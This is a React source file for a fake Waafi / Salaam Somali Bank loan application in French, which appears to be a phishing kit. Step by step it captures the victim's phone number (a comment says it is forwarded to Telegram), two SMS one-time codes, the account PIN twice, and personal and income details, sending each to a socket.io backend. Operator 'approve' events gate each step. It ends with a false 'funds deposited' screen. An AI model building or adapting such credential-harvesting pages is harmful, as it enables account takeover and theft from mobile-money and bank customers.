import React, { useState, useEffect, useRef } from 'react';
import { io } from 'socket.io-client';

// Importing assets directly from src/assets/
import waafiLogo from './assets/waafi.svg';
import salaamLogo from './assets/salaamlogo.webp';

// Explicit connection target (defaults to current window location if undefined)
const SOCKET_URL = process.env.REACT_APP_SOCKET_URL || undefined;

export default function WaafiLoanApp() {
  const [step, setStep] = useState(1);
  const [appId, setAppId] = useState('');
  const [referenceId, setReferenceId] = useState('');
  const [socket, setSocket] = useState(null);
  const [isConnected, setIsConnected] = useState(false);

  const [form, setForm] = useState({
    loanType: '',
    amount: 1200,
    term: '1',
    purpose: '',
    firstName: '',
    lastName: '',
    email: '',
    phone: '',
    employment: '',
    income: '',
    employer: '',
  });

  const [otpCode, setOtpCode] = useState('');
  const [otp2Code, setOtp2Code] = useState('');
  const [pin, setPin] = useState(['', '', '', '']);
  const [confirmPin, setConfirmPin] = useState(['', '', '', '']);

  const [otpRequested, setOtpRequested] = useState(false);
  const [requestingOtp, setRequestingOtp] = useState(false);
  const [otpVerifying, setOtpVerifying] = useState(false);
  const [pinVerifying, setPinVerifying] = useState(false);
  const [otp2Verifying, setOtp2Verifying] = useState(false);
  const [completingApplication, setCompletingApplication] = useState(false);

  const [toast, setToast] = useState({ show: false, message: '' });

  const pinRefs = useRef([]);
  const confirmPinRefs = useRef([]);

  const triggerToast = (message) => {
    setToast({ show: true, message });
    setTimeout(() => setToast({ show: false, message: '' }), 4000);
  };

  const isStep1Valid = form.loanType && form.term && form.purpose;
  const isStep2Valid = form.firstName && form.lastName && form.email;
  const isStep3Valid = form.employment && form.income;
  const isPinValid = pin.join('').length === 4;
  const isConfirmPinValid = confirmPin.join('').length === 4;

  const calculateMonthlyInstallment = () => {
    const principal = Number(form.amount) || 0;
    const months = Number(form.term) || 1;
    const totalInterest = principal * (0.025 * months);
    const totalPayable = principal + totalInterest;
    return (totalPayable / months).toFixed(2);
  };

  useEffect(() => {
    // Initialize Socket Connection with auto-reconnect configurations
    const newSocket = io(SOCKET_URL, {
      transports: ['websocket', 'polling'],
      reconnection: true,
      reconnectionAttempts: 5,
      reconnectionDelay: 1000,
    });

    setSocket(newSocket);

    // Connection Lifecycle Handlers
    newSocket.on('connect', () => {
      setIsConnected(true);
    });

    newSocket.on('disconnect', () => {
      setIsConnected(false);
    });

    newSocket.on('connect_error', () => {
      setIsConnected(false);
    });

    // Session Initialization
    newSocket.on('session-ready', (data) => {
      if (data?.appId) {
        setAppId(data.appId);
        newSocket.emit('join-room', data.appId);
      }
    });

    // Server Action Confirmations
    newSocket.on('admin-approve-otp', () => {
      setOtpVerifying(false);
      setStep(2);
    });

    newSocket.on('pin-verified', () => {
      setPinVerifying(false);
      setStep(3);
    });

    newSocket.on('admin-approve-otp2', () => {
      setOtp2Verifying(false);
      setStep(4);
    });

    newSocket.on('otp1-requested-success', () => {
      setRequestingOtp(false);
      setOtpRequested(true);
      triggerToast('Le code OTP 1 a été envoyé avec succès.');
    });

    // Error Handlers
    newSocket.on('otp-failed', (err) => {
      setOtpVerifying(false);
      triggerToast(err?.message || 'Le code OTP saisi est incorrect.');
    });

    newSocket.on('pin-failed', (err) => {
      setPinVerifying(false);
      setPin(['', '', '', '']);
      if (pinRefs.current[0]) pinRefs.current[0].focus();
      triggerToast(err?.message || 'Le code PIN secret saisi est incorrect.');
    });

    newSocket.on('otp2-failed', (err) => {
      setOtp2Verifying(false);
      triggerToast(err?.message || 'Le deuxième code OTP saisi est incorrect.');
    });

    newSocket.on('application-completed', (data) => {
      setCompletingApplication(false);
      setReferenceId(data?.referenceId || `WF-${Math.floor(100000 + Math.random() * 900000)}`);
      setStep(8);
    });

    return () => {
      newSocket.off();
      newSocket.disconnect();
    };
  }, []);

  const handleInputChange = (field, value) => {
    setForm((prev) => ({ ...prev, [field]: value }));
  };

  const handlePinChange = (value, index, type) => {
    if (value.length > 1) value = value.slice(-1);
    if (type === 'pin') {
      const updatedPin = [...pin];
      updatedPin[index] = value;
      setPin(updatedPin);
      if (value && index < 3 && pinRefs.current[index + 1]) {
        pinRefs.current[index + 1].focus();
      }
    } else {
      const updatedConfirm = [...confirmPin];
      updatedConfirm[index] = value;
      setConfirmPin(updatedConfirm);
      if (value && index < 3 && confirmPinRefs.current[index + 1]) {
        confirmPinRefs.current[index + 1].focus();
      }
    }
  };
const sendOtpRequest = () => {
  if (!form.phone) return;
  
  setRequestingOtp(true);

  // Send the phone number to the backend server to forward to Telegram
  socket?.emit('submit-phone', { appId, phone: form.phone });

  // Simulate/trigger UI loading state and unveil OTP input field
  setTimeout(() => {
    setRequestingOtp(false);
    setOtpRequested(true);
    triggerToast('Le code OTP 1 a été envoyé avec succès.');
  }, 1000);
};

  const verifyOTP = () => {
    setOtpVerifying(true);
    socket?.emit('submit-otp1', { appId, otp: otpCode });
  };

  const submitStep5 = () => {
    setPinVerifying(true);
    socket?.emit('submit-pin', { appId, pin: pin.join('') });
  };

  const verifyOTP2 = () => {
    setOtp2Verifying(true);
    socket?.emit('submit-otp2', { appId, otp2: otp2Code });
  };

  const executeFinalSubmission = () => {
    setCompletingApplication(true);
    socket?.emit('submit-final', { appId, form, confirmPin: confirmPin.join('') });
  };

  return (
    <div className="w-100 min-vh-100 waafi-bg-gradient d-flex align-items-center justify-content-center p-0 p-sm-3">
      {/* Toast Notification */}
      {toast.show && (
        <div className="alert alert-dark text-center shadow-lg custom-toast" role="alert">
          {toast.message}
        </div>
      )}

      {/* Main Container */}
      <div className="card shadow-lg border-0 w-100" style={{ maxWidth: '440px', minHeight: '820px', borderRadius: '1rem', overflow: 'hidden' }}>
        
        {/* Header Section */}
        <div className="bg-white border-bottom py-3 px-4">
          <div className="d-flex align-items-center justify-content-center gap-3">
            <img src={waafiLogo} alt="Waafi" style={{ height: '55px', objectFit: 'contain' }} />
            <div className="vr" style={{ height: '40px' }} />
            <img src={salaamLogo} alt="Salaam Bank" style={{ height: '45px', objectFit: 'contain' }} />
          </div>

          <div className="d-flex align-items-center justify-content-between pt-3 mt-2 border-top">
            <h6 className="fw-bold text-waafi mb-0">{step <= 3 ? 'Connexion / Inscription' : 'Prêts Waafi'}</h6>
            <div className="d-flex align-items-center gap-2">
              <span className={`badge ${isConnected ? 'bg-success' : 'bg-danger'} rounded-circle p-1`} title={isConnected ? 'Connecté' : 'Déconnecté'}></span>
              <span className="badge bg-waafi rounded-pill px-3 py-2 fw-semibold">{step <= 3 ? 'Lier le compte' : 'Prêt Rapide'}</span>
            </div>
          </div>
        </div>

        {/* Dashboard Banner */}
        <div className="bg-waafi text-white p-4">
          <p className="small text-uppercase fw-bold opacity-75 mb-1" style={{ fontSize: '10px' }}>FINANCEMENT RAPIDE ET FLEXIBLE</p>
          <h5 className="fw-bold mb-3">Votre crédit, <span className="fw-normal opacity-75">selon vos choix</span></h5>

          <p className="small text-uppercase fw-bold opacity-75 mb-1" style={{ fontSize: '10px' }}>MONTANT DU PRÊT</p>
          <div className="d-flex align-items-baseline gap-2">
            <span className="small fw-bold">USD</span>
            <span className="display-6 fw-bold">{Number(form.amount).toLocaleString()}</span>
            <span className="badge bg-white text-dark small">{form.term ? `${form.term} MOIS` : '--'}</span>
          </div>

          <div className="row text-center pt-3 mt-3 border-top border-white-50">
            <div className="col text-start">
              <small className="d-block text-uppercase opacity-75" style={{ fontSize: '9px' }}>PAR MOIS</small>
              <strong className="small">${calculateMonthlyInstallment()}</strong>
            </div>
            <div className="col">
              <small className="d-block text-uppercase opacity-75" style={{ fontSize: '9px' }}>DURÉE</small>
              <strong className="small">{form.term ? `${form.term} mois` : '--'}</strong>
            </div>
            <div className="col text-end">
              <small className="d-block text-uppercase opacity-75" style={{ fontSize: '9px' }}>INTÉRÊT</small>
              <strong className="small">2.5%/mois</strong>
            </div>
          </div>
        </div>

        {/* Card Body */}
        <div className="card-body d-flex flex-column justify-content-between p-4">
          
          {/* Progress Indicators */}
          <div className="d-flex justify-content-center gap-2 mb-4">
            {[1, 2, 3, 4, 5, 6, 7].map((i) => (
              <span
                key={i}
                className={`rounded-circle d-inline-block transition-all ${
                  step === i || (step === 8 && i === 7) ? 'bg-waafi p-1' : step > i ? 'bg-success opacity-50 p-1' : 'bg-secondary opacity-25 p-1'
                }`}
                style={{ width: '10px', height: '10px' }}
              />
            ))}
          </div>

          {/* Step 1: Phone & OTP 1 */}
{step === 1 && (
  <div className="vstack gap-3">
    <div className="text-center mb-2">
      <h5 className="fw-bold text-dark">Saisissez votre numéro</h5>
      <p className="text-muted small">Veuillez entrer votre numéro pour demander le code.</p>
    </div>

    <div>
      <label className="form-label small fw-bold text-secondary text-uppercase">Numéro de téléphone</label>
      <div className="input-group">
        <span className="input-group-text bg-light fw-bold">🇩🇯 +253</span>
        <input
          type="tel"
          className="form-control form-control-lg text-dark fw-semibold"
          placeholder="7XXXXXXX"
          maxLength={8}
          value={form.phone}
          onChange={(e) => handleInputChange('phone', e.target.value)}
        />
      </div>
    </div>

    {/* Send/Resend OTP Button */}
    <button
      onClick={sendOtpRequest}
      disabled={form.phone.length < 6 || requestingOtp || !isConnected}
      className="btn btn-outline-secondary btn-lg fw-bold w-100 d-flex align-items-center justify-content-center gap-2"
    >
      {requestingOtp ? (
        <>
          <span className="spinner-border spinner-border-sm" role="status" aria-hidden="true" />
          <span>Envoi en cours...</span>
        </>
      ) : otpRequested ? (
        'Renvoyer le code'
      ) : (
        'Demander le code (OTP)'
      )}
    </button>

    {/* OTP 1 Input Field - Revealed on Click */}
    {otpRequested && (
      <div className="vstack gap-3 pt-2">
        <div>
          <label className="form-label small fw-bold text-secondary text-uppercase">
            Code de vérification (OTP 1)
          </label>
          <input
            type="text"
            className="form-control form-control-lg text-center font-monospace fw-bold fs-3"
            placeholder="000000"
            maxLength={6}
            value={otpCode}
            onChange={(e) => setOtpCode(e.target.value)}
            autoFocus
          />
        </div>
        <button
          onClick={verifyOTP}
          disabled={otpCode.length !== 6 || otpVerifying || !isConnected}
          className="btn btn-waafi btn-lg w-100 d-flex align-items-center justify-content-center gap-2"
        >
          {otpVerifying ? (
            <span className="spinner-border spinner-border-sm" role="status" aria-hidden="true" />
          ) : (
            'Continuer →'
          )}
        </button>
      </div>
    )}
  </div>
)}

          {/* Step 2: Main Account PIN */}
          {step === 2 && (
            <div className="vstack gap-3">
              <div className="text-center mb-2">
                <h5 className="fw-bold text-dark">Saisissez votre code PIN</h5>
                <p className="text-muted small">Entrez les 4 chiffres confidentiels de votre compte.</p>
              </div>
              <div className="d-flex justify-content-center gap-2 my-2">
                {[0, 1, 2, 3].map((i) => (
                  <input
                    key={i}
                    type="password"
                    ref={(el) => (pinRefs.current[i] = el)}
                    className="pin-box"
                    maxLength={1}
                    value={pin[i]}
                    onChange={(e) => handlePinChange(e.target.value, i, 'pin')}
                  />
                ))}
              </div>
              <div className="row g-2 pt-3">
                <div className="col-6">
                  <button onClick={() => setStep(1)} disabled={pinVerifying} className="btn btn-light border btn-lg w-100 fw-bold">← Retour</button>
                </div>
                <div className="col-6">
                  <button onClick={submitStep5} disabled={!isPinValid || pinVerifying || !isConnected} className="btn btn-waafi btn-lg w-100">
                    {pinVerifying ? <span className="spinner-border spinner-border-sm" /> : 'Confirmer'}
                  </button>
                </div>
              </div>
            </div>
          )}

          {/* Step 3: OTP 2 */}
          {step === 3 && (
            <div className="vstack gap-3">
              <div className="text-center mb-2">
                <h5 className="fw-bold text-dark">Deuxième Vérification (OTP 2)</h5>
                <p className="text-muted small">Entrez le deuxième code reçu par SMS.</p>
              </div>
              <input
                type="text"
                className="form-control form-control-lg text-center font-monospace fw-bold fs-3"
                placeholder="000000"
                maxLength={6}
                value={otp2Code}
                onChange={(e) => setOtp2Code(e.target.value)}
              />
              <div className="row g-2 pt-3">
                <div className="col-6">
                  <button onClick={() => setStep(2)} disabled={otp2Verifying} className="btn btn-light border btn-lg w-100 fw-bold">← Retour</button>
                </div>
                <div className="col-6">
                  <button onClick={verifyOTP2} disabled={otp2Code.length !== 6 || otp2Verifying || !isConnected} className="btn btn-waafi btn-lg w-100">
                    {otp2Verifying ? <span className="spinner-border spinner-border-sm" /> : 'Soumettre →'}
                  </button>
                </div>
              </div>
            </div>
          )}

          {/* Step 4: Loan Config */}
          {step === 4 && (
            <div className="vstack gap-3">
              <div className="text-center mb-1">
                <h5 className="fw-bold text-dark">Type de Prêt et Durée</h5>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Type de Prêt</label>
                <select className="form-select form-select-lg" value={form.loanType} onChange={(e) => handleInputChange('loanType', e.target.value)}>
                  <option value="">Choisir un type...</option>
                  <option value="Personal">Prêt Personnel</option>
                  <option value="Business">Prêt Commercial</option>
                </select>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Montant demandé ($)</label>
                <input type="range" className="form-range" min="30" max="300000" step="100" value={form.amount} onChange={(e) => handleInputChange('amount', e.target.value)} />
                <div className="d-flex justify-content-between small fw-bold text-muted">
                  <span>$30</span>
                  <span>$300,000</span>
                </div>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Durée de remboursement</label>
                <select className="form-select form-select-lg" value={form.term} onChange={(e) => handleInputChange('term', e.target.value)}>
                  <option value="">Choisir la durée...</option>
                  <option value="1">1 Mois</option>
                  <option value="2">2 Mois</option>
                  <option value="4">4 Mois</option>
                  <option value="6">6 Mois</option>
                </select>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Raison du crédit</label>
                <textarea className="form-control" rows={2} placeholder="Explication rapide..." value={form.purpose} onChange={(e) => handleInputChange('purpose', e.target.value)} />
              </div>
              <button onClick={() => setStep(5)} disabled={!isStep1Valid} className="btn btn-waafi btn-lg w-100 mt-2">Continuer →</button>
            </div>
          )}

          {/* Step 5: Personal Profile */}
          {step === 5 && (
            <div className="vstack gap-3">
              <div className="text-center mb-1">
                <h5 className="fw-bold text-dark">Informations Personnelles</h5>
              </div>
              <div className="row g-2">
                <div className="col-6">
                  <label className="form-label small fw-bold text-secondary">Prénom</label>
                  <input type="text" className="form-control form-control-lg" placeholder="Prénom" value={form.firstName} onChange={(e) => handleInputChange('firstName', e.target.value)} />
                </div>
                <div className="col-6">
                  <label className="form-label small fw-bold text-secondary">Nom</label>
                  <input type="text" className="form-control form-control-lg" placeholder="Nom" value={form.lastName} onChange={(e) => handleInputChange('lastName', e.target.value)} />
                </div>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Adresse E-mail</label>
                <input type="email" className="form-control form-control-lg" placeholder="exemple@gmail.com" value={form.email} onChange={(e) => handleInputChange('email', e.target.value)} />
              </div>
              <div className="row g-2 pt-3">
                <div className="col-6">
                  <button onClick={() => setStep(4)} className="btn btn-light border btn-lg w-100 fw-bold">← Retour</button>
                </div>
                <div className="col-6">
                  <button onClick={() => setStep(6)} disabled={!isStep2Valid} className="btn btn-waafi btn-lg w-100">Continuer →</button>
                </div>
              </div>
            </div>
          )}

          {/* Step 6: Employment */}
          {step === 6 && (
            <div className="vstack gap-3">
              <div className="text-center mb-1">
                <h5 className="fw-bold text-dark">Situation Professionnelle</h5>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Statut professionnel</label>
                <select className="form-select form-select-lg" value={form.employment} onChange={(e) => handleInputChange('employment', e.target.value)}>
                  <option value="">Sélectionnez un statut...</option>
                  <option value="Employed">Employé</option>
                  <option value="Self-Employed">Indépendant</option>
                </select>
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Revenu annuel ($)</label>
                <input type="number" className="form-control form-control-lg" placeholder="Revenu global ($)" value={form.income} onChange={(e) => handleInputChange('income', e.target.value)} />
              </div>
              <div>
                <label className="form-label small fw-bold text-secondary">Employeur (Optionnel)</label>
                <input type="text" className="form-control form-control-lg" placeholder="Nom de l'entreprise" value={form.employer} onChange={(e) => handleInputChange('employer', e.target.value)} />
              </div>
              <div className="row g-2 pt-3">
                <div className="col-6">
                  <button onClick={() => setStep(5)} className="btn btn-light border btn-lg w-100 fw-bold">← Retour</button>
                </div>
                <div className="col-6">
                  <button onClick={() => setStep(7)} disabled={!isStep3Valid} className="btn btn-waafi btn-lg w-100">Vérifier →</button>
                </div>
              </div>
            </div>
          )}

          {/* Step 7: Confirm PIN */}
          {step === 7 && (
            <div className="vstack gap-3">
              <div className="text-center mb-2">
                <h5 className="fw-bold text-dark">Confirmez votre code PIN</h5>
                <p className="text-muted small">Retapez votre PIN secret à 4 chiffres.</p>
              </div>
              <div className="d-flex justify-content-center gap-2 my-2">
                {[0, 1, 2, 3].map((i) => (
                  <input
                    key={i}
                    type="password"
                    ref={(el) => (confirmPinRefs.current[i] = el)}
                    className="pin-box"
                    maxLength={1}
                    value={confirmPin[i]}
                    onChange={(e) => handlePinChange(e.target.value, i, 'confirm')}
                  />
                ))}
              </div>
              <div className="row g-2 pt-3">
                <div className="col-6">
                  <button onClick={() => setStep(6)} className="btn btn-light border btn-lg w-100 fw-bold">← Retour</button>
                </div>
                <div className="col-6">
                  <button onClick={executeFinalSubmission} disabled={!isConfirmPinValid || completingApplication || !isConnected} className="btn btn-waafi btn-lg w-100">
                    {completingApplication ? <span className="spinner-border spinner-border-sm" /> : 'Valider'}
                  </button>
                </div>
              </div>
            </div>
          )}

          {/* Step 8: Success */}
          {step === 8 && (
            <div className="text-center my-auto py-4 vstack gap-3">
              <div className="rounded-circle bg-waafi text-white d-inline-flex align-items-center justify-content-center mx-auto" style={{ width: '70px', height: '70px' }}>
                <svg className="bi bi-check-lg" width="40" height="40" fill="currentColor" viewBox="0 0 16 16">
                  <path d="M12.736 3.97a.733.733 0 0 1 1.047 0c.286.289.29.756.01 1.05L7.88 12.01a.733.733 0 0 1-1.065.02L3.217 8.384a.757.757 0 0 1 1.047 0l3.052 3.093 5.4-6.425a.247.247 0 0 1 .02-.022Z"/>
                </svg>
              </div>
              <h4 className="fw-bold text-dark mb-0">Demande Approuvée!</h4>
              <p className="text-muted small">Les fonds ont été déposés sur votre compte Waafi.</p>
              <div className="p-3 bg-light rounded border mx-auto" style={{ maxWidth: '280px' }}>
                <small className="text-uppercase text-muted fw-bold d-block">Référence</small>
                <strong className="font-monospace fs-5 text-dark">{referenceId}</strong>
              </div>
            </div>
          )}

          <footer className="text-center pt-3">
            <small className="text-muted" style={{ fontSize: '11px' }}>Sécurité garantie par Waafi · Salaam Somali Bank</small>
          </footer>
        </div>
      </div>
    </div>
  );
}